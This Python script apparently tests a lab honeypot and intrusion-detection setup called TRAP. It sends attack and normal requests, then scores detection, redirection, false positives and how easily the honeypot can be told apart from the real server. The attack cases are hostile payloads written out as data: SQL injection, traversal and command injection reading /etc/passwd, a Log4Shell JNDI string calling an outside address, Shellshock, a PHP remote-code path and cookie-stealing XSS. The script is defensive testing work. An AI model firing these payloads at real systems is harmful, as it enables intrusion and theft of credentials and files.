#!/usr/bin/env python3
"""Fire a fixed set of attacks and normal requests at the TRAP lab and measure the result.

Run as root on the Defender, where the attacker network namespace lives:

    sudo python3 tools/lab_attack_test.py --netns trap-attacker --target 192.168.56.10 \
        --out evidence/lab-tests

Every case uses its own new source address (added to the namespace for the run
and removed afterwards), so one case's redirect never decides another.
Afterwards the script reads the Nginx access log, Suricata eve.json, the
Decision Engine decisions and the synced Cowrie log and reports, per case and
in total:

    detected        Suricata raised at least one alert for that source
    first_honeypot  the FIRST request already went to the honeypot (gate / prefilter)
    redirected      the Decision Engine redirected the source
    false positive  a normal case that raised an alert or was redirected
    gate_ms         how long Nginx held the request

It also compares what an attacker can see on the real server and on the
honeypot (HTTP headers, SSH banner), since a difference gives the honeypot away.
Nothing on the servers is changed; only the namespace addresses are added and removed.
"""
from __future__ import annotations

import argparse
from collections import defaultdict
from datetime import datetime, timezone
import ipaddress
import json
from pathlib import Path
import socket
import subprocess
import sys
import time

HTTP_CASES = [
    # id, attack?, method, path, user agent, body
    # ET 2006446 / 2011042 need a ";" after SELECT (pcre .+(?:\x3b|\x253b)): without it no SQLi rule fires.
    ("sqli-uri", True, "GET", "/?id=1%20UNION%20SELECT%201,2,3%3B--", None, None),
    # Not in the Nginx prefilter, so a first-request hit here comes from the gate (SID 2011042, 35+5=40).
    ("sqli-concat-gate", True, "GET", "/?id=1%20SELECT%20CONCAT(0x71,user())%3B--", None, None),
    ("sqli-body", True, "POST", "/login", None, "user=admin' UNION SELECT password FROM users--&pass=x"),
    ("traversal-passwd", True, "GET", "/download?file=../../../../etc/passwd", None, None),
    ("dotenv", True, "GET", "/.env", None, None),
    ("htpasswd", True, "GET", "/.htpasswd", None, None),
    ("wp-config-backup", True, "GET", "/wp-config.php.bak", None, None),
    ("cmd-injection", True, "GET", "/cgi-bin/ping?host=127.0.0.1;cat%20/etc/passwd", None, None),
    ("log4shell-ua", True, "GET", "/", "${jndi:ldap://203.0.113.9/a}", None),
    ("shellshock-ua", True, "GET", "/cgi-bin/status", "() { :; }; /bin/cat /etc/passwd", None),
    ("sqlmap-ua", True, "GET", "/?id=1", "sqlmap/1.8#stable (https://sqlmap.org)", None),
    ("nikto-ua", True, "GET", "/", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)", None),
    ("nmap-nse-ua", True, "GET", "/", "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html) Nmap NSE", None),
    ("xss", True, "GET", "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", None, None),
    ("php-rce", True, "GET", "/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id", None, None),
    ("normal-home", False, "GET", "/", None, None),
    ("normal-page", False, "GET", "/about", None, None),
    ("normal-search", False, "GET", "/search?q=office+chair", None, None),
    ("normal-login", False, "POST", "/login", None, "user=somchai&pass=Summer2025"),
    ("normal-static", False, "GET", "/favicon.ico", None, None),
    ("normal-api", False, "GET", "/api/products?page=2&sort=price", None, None),
]
SHELL_CASES = [
    # id, attack?, protocol, kind
    ("ssh-first-connection", True, "ssh", "connect"),
    ("ssh-libssh-burst", True, "ssh", "burst"),
    ("telnet-bad-login", True, "telnet", "login"),
]
BROWSER_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"


def run(cmd, **kw):
    return subprocess.run(cmd, capture_output=True, text=True, **kw)


class Namespace:
    def __init__(self, name: str, iface: str | None):
        self.name = name
        self.iface = iface or self._iface()
        self.added: list[str] = []

    def _iface(self) -> str:
        out = run(["ip", "netns", "exec", self.name, "ip", "-o", "link", "show"]).stdout
        for line in out.splitlines():
            name = line.split(":")[1].strip().split("@")[0]
            if name != "lo":
                return name
        raise SystemExit(f"no interface in namespace {self.name}")

    def add(self, address: str) -> None:
        result = run(["ip", "netns", "exec", self.name, "ip", "addr", "add", f"{address}/32", "dev", self.iface])
        if result.returncode != 0 and "File exists" not in result.stderr:
            raise SystemExit(f"cannot add {address}: {result.stderr.strip()}")
        self.added.append(address)

    def cleanup(self) -> None:
        for address in self.added:
            run(["ip", "netns", "exec", self.name, "ip", "addr", "del", f"{address}/32", "dev", self.iface])

    def exec(self, cmd, **kw):
        return run(["ip", "netns", "exec", self.name] + cmd, **kw)

    def python(self, code: str, *args, timeout=30):
        return self.exec([sys.executable, "-c", code, *map(str, args)], timeout=timeout)


def http_case(ns: Namespace, source: str, target: str, scheme: str, case) -> dict:
    case_id, _attack, method, path, agent, body = case
    marker = ("&" if "?" in path else "?") + f"trapcase={case_id}"
    cmd = ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{time_total}", "--max-time", "15",
           "--interface", source, "-X", method, "-A", agent or BROWSER_UA,
           f"{scheme}://{target}{path}{marker}"]
    if body is not None:
        cmd += ["--data", body]
    result = ns.exec(cmd, timeout=30)
    code, _, seconds = result.stdout.strip().partition(" ")
    return {"status": code, "seconds": float(seconds or 0), "marker": f"trapcase={case_id}"}


SHELL_CODE = r"""
import socket, sys, time
source, target, port, kind = sys.argv[1], sys.argv[2], int(sys.argv[3]), sys.argv[4]
def connect():
    s = socket.socket(); s.settimeout(5); s.bind((source, 0)); s.connect((target, port)); return s
out = []
if kind == "connect":
    s = connect(); out.append(s.recv(256).decode(errors="replace").strip()); s.close()
elif kind == "burst":
    for _ in range(7):
        try:
            s = connect(); out.append(s.recv(256).decode(errors="replace").strip())
            s.sendall(b"SSH-2.0-libssh_0.10.6\r\n"); time.sleep(0.3); s.close()
        except OSError as exc:
            out.append(type(exc).__name__)
        time.sleep(0.5)
elif kind == "login":
    s = connect(); time.sleep(1); s.recv(4096)
    for line in (b"root\r\n", b"wrong-password\r\n"):
        s.sendall(line); time.sleep(1.5)
    try:
        out.append(s.recv(4096).decode(errors="replace").strip()[-80:])
    except OSError:
        pass
    s.close()
print(repr(out))
"""


def shell_case(ns: Namespace, source: str, target: str, case) -> dict:
    _id, _attack, protocol, kind = case
    port = 22 if protocol == "ssh" else 23
    result = ns.python(SHELL_CODE, source, target, port, kind, timeout=60)
    return {"output": (result.stdout or result.stderr).strip()[:300]}


def _time(row: dict):
    for key in ("timestamp", "start_time", "time"):
        value = row.get(key)
        if value:
            try:
                return datetime.fromisoformat(str(value).replace("Z", "+00:00")).timestamp()
            except ValueError:
                continue
    return None


def read_jsonl(path: Path, since: float) -> list:
    """Rows written since the run started (older runs may have used the same addresses)."""
    rows = []
    try:
        with path.open(encoding="utf-8", errors="replace") as stream:
            stream.seek(max(0, path.stat().st_size - 200_000_000))
            for line in stream:
                try:
                    row = json.loads(line)
                except ValueError:
                    continue
                when = _time(row) if isinstance(row, dict) else None
                if when is None or when >= since - 1:
                    rows.append(row)
    except OSError:
        return []
    return rows


def alert_source(raw: dict) -> str:
    """Attacker address for an alert, as the Decision Engine sees it."""
    sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
    from defender.decision_engine.adaptive_defender.models import Event
    try:
        return Event.from_eve(raw).source_ip
    except Exception:
        return str(raw.get("src_ip"))


def evaluate(cases: list, nginx_rows: list, alerts: list, decisions: list, cowrie_rows: list) -> dict:
    by_marker = defaultdict(list)
    for row in nginx_rows:
        request = str(row.get("request", ""))
        if "trapcase=" in request:
            marker = "trapcase=" + request.split("trapcase=", 1)[1].split()[0].split("&")[0]
            by_marker[marker].append(row)
    sids = defaultdict(set)
    for raw in alerts:
        if raw.get("event_type") == "alert":
            sids[alert_source(raw)].add((raw.get("alert") or {}).get("signature_id"))
    actions = defaultdict(list)
    for row in decisions:
        if row.get("source_ip"):
            actions[row["source_ip"]].append(row.get("action"))
    cowrie_sources = {row.get("src_ip") for row in cowrie_rows if row.get("eventid") == "cowrie.session.connect"}
    results = []
    for case in cases:
        row = dict(case)
        source = case["source"]
        row["alerts"] = sorted(s for s in sids.get(source, ()) if s)
        row["detected"] = bool(row["alerts"])
        row["redirected"] = any(str(a).startswith("redirect_") for a in actions.get(source, ()))
        if case["kind"] == "http":
            hits = by_marker.get(case.get("marker"), [])
            first = hits[0] if hits else {}
            row["first_profile"] = first.get("profile")
            row["gate"] = first.get("gate")
            row["gate_ms"] = first.get("gate_ms")
            row["first_honeypot"] = bool(first) and first.get("profile") not in (None, "real")
        else:
            row["first_honeypot"] = source in cowrie_sources
        results.append(row)
    attacks = [r for r in results if r["attack"]]
    normal = [r for r in results if not r["attack"]]
    gate_times = [int(r["gate_ms"]) for r in results if str(r.get("gate_ms") or "").isdigit()]

    def share(rows, key):
        return round(sum(1 for r in rows if r[key]) / len(rows), 3) if rows else None
    return {"cases": results,
            "summary": {"attack_cases": len(attacks), "normal_cases": len(normal),
                        "detection_rate": share(attacks, "detected"),
                        "first_request_to_honeypot_rate": share(attacks, "first_honeypot"),
                        "redirect_rate": share(attacks, "redirected"),
                        "false_positive_alert_rate": share(normal, "detected"),
                        "false_positive_redirect_rate": share(normal, "redirected"),
                        "false_positive_first_honeypot_rate": share(normal, "first_honeypot"),
                        "gate_ms_max": max(gate_times) if gate_times else None,
                        "gate_ms_median": sorted(gate_times)[len(gate_times) // 2] if gate_times else None}}


def banner(host: str, port: int) -> str:
    try:
        with socket.create_connection((host, port), timeout=5) as s:
            return s.recv(256).decode(errors="replace").strip()
    except OSError as exc:
        return f"error: {exc}"


def http_headers(url: str) -> dict:
    result = run(["curl", "-sk", "-D", "-", "-o", "/dev/null", "--max-time", "10", url])
    headers = {}
    for line in result.stdout.splitlines()[1:]:
        if ":" in line:
            key, _, value = line.partition(":")
            headers[key.strip().lower()] = value.strip()
    return headers


def fingerprint(real: str, honeypot: str, real_http: str, honeypot_http: str) -> dict:
    """What an attacker could compare before and after being redirected."""
    checks = {"ssh_banner": (banner(real, 22), banner(honeypot, 2222))}
    real_headers, honeypot_headers = http_headers(real_http), http_headers(honeypot_http)
    for key in ("server", "x-powered-by"):
        checks[f"http_{key}"] = (real_headers.get(key, ""), honeypot_headers.get(key, ""))
    checks["http_header_names_only_on_honeypot"] = ("", ",".join(sorted(set(honeypot_headers) - set(real_headers)
                                                                     - {"date", "content-length", "etag", "last-modified"})))
    return {name: {"real": a, "honeypot": b, "same": a == b} for name, (a, b) in checks.items()}


def markdown(report: dict) -> str:
    s = report["summary"]
    lines = [f"# TRAP lab test {report['started']}", "",
             "| metric | value |", "|---|---|"]
    for key, value in s.items():
        lines.append(f"| {key} | {value} |")
    lines += ["", "| case | attack | source | alerts | first request | gate | gate ms | redirected |",
              "|---|---|---|---|---|---|---:|---|"]
    for row in report["cases"]:
        first = row.get("first_profile") or ("cowrie" if row["first_honeypot"] else "real")
        lines.append(f"| {row['id']} | {'yes' if row['attack'] else ''} | {row['source']} | "
                     f"{', '.join(map(str, row['alerts'][:6]))} | {first} | {row.get('gate') or ''} | "
                     f"{row.get('gate_ms') or ''} | {'yes' if row['redirected'] else ''} |")
    if report.get("fingerprint"):
        lines += ["", "## Real vs honeypot (what an attacker can compare)", "", "| check | real | honeypot | same |",
                  "|---|---|---|---|"]
        for name, item in report["fingerprint"].items():
            lines.append(f"| {name} | {item['real'][:60]} | {item['honeypot'][:60]} | {'yes' if item['same'] else 'NO'} |")
    return "\n".join(lines) + "\n"


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--netns", default="trap-attacker")
    parser.add_argument("--iface", help="interface inside the namespace (default: the first one)")
    parser.add_argument("--target", default="192.168.56.10", help="Defender outer address")
    parser.add_argument("--first-source", default="192.168.56.150", help="first test source; one per case")
    parser.add_argument("--https", action="store_true", help="also run every web case over HTTPS")
    parser.add_argument("--settle", type=float, default=8.0, help="seconds to wait for logs and log sync")
    parser.add_argument("--nginx-log", default="/var/log/nginx/adaptive_access.json")
    parser.add_argument("--eve", default="/var/log/suricata/eve.json")
    parser.add_argument("--decisions", default="/var/log/adaptive-defender/decisions.jsonl")
    parser.add_argument("--cowrie-log", default="/var/log/trap/honeypot/cowrie.json")
    parser.add_argument("--real", default="10.10.10.3", help="real server, for the fingerprint check")
    parser.add_argument("--honeypot", default="10.10.10.2")
    parser.add_argument("--real-http", default="http://10.10.10.3:8080/")
    parser.add_argument("--honeypot-http", default="http://10.10.10.2:8084/")
    parser.add_argument("--out", type=Path, default=Path("evidence/lab-tests"))
    args = parser.parse_args()

    started = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    ns = Namespace(args.netns, args.iface)
    next_ip = ipaddress.ip_address(args.first_source)
    cases = []
    begin = time.time()
    try:
        schemes = ["http"] + (["https"] if args.https else [])
        for scheme in schemes:
            for case in HTTP_CASES:
                source = str(next_ip); next_ip += 1
                ns.add(source)
                result = http_case(ns, source, args.target, scheme, case)
                cases.append({"id": f"{scheme}-{case[0]}", "attack": case[1], "kind": "http", "source": source,
                              **result})
                time.sleep(0.3)
        for case in SHELL_CASES:
            source = str(next_ip); next_ip += 1
            ns.add(source)
            cases.append({"id": case[0], "attack": case[1], "kind": case[2], "source": source,
                          **shell_case(ns, source, args.target, case)})
        print(f"{len(cases)} cases sent, waiting {args.settle}s for logs", file=sys.stderr)
        time.sleep(args.settle)
    finally:
        ns.cleanup()
    report = evaluate(cases, read_jsonl(Path(args.nginx_log), begin), read_jsonl(Path(args.eve), begin),
                      read_jsonl(Path(args.decisions), begin), read_jsonl(Path(args.cowrie_log), begin))
    report["started"] = started
    report["fingerprint"] = fingerprint(args.real, args.honeypot, args.real_http, args.honeypot_http)
    out = args.out / started
    out.mkdir(parents=True, exist_ok=True)
    (out / "report.json").write_text(json.dumps(report, indent=1, ensure_ascii=False) + "\n", encoding="utf-8")
    (out / "report.md").write_text(markdown(report), encoding="utf-8")
    print(json.dumps(report["summary"], indent=1))
    print(f"-> {out}/report.md")
    return 0


if __name__ == "__main__":
    sys.exit(main())
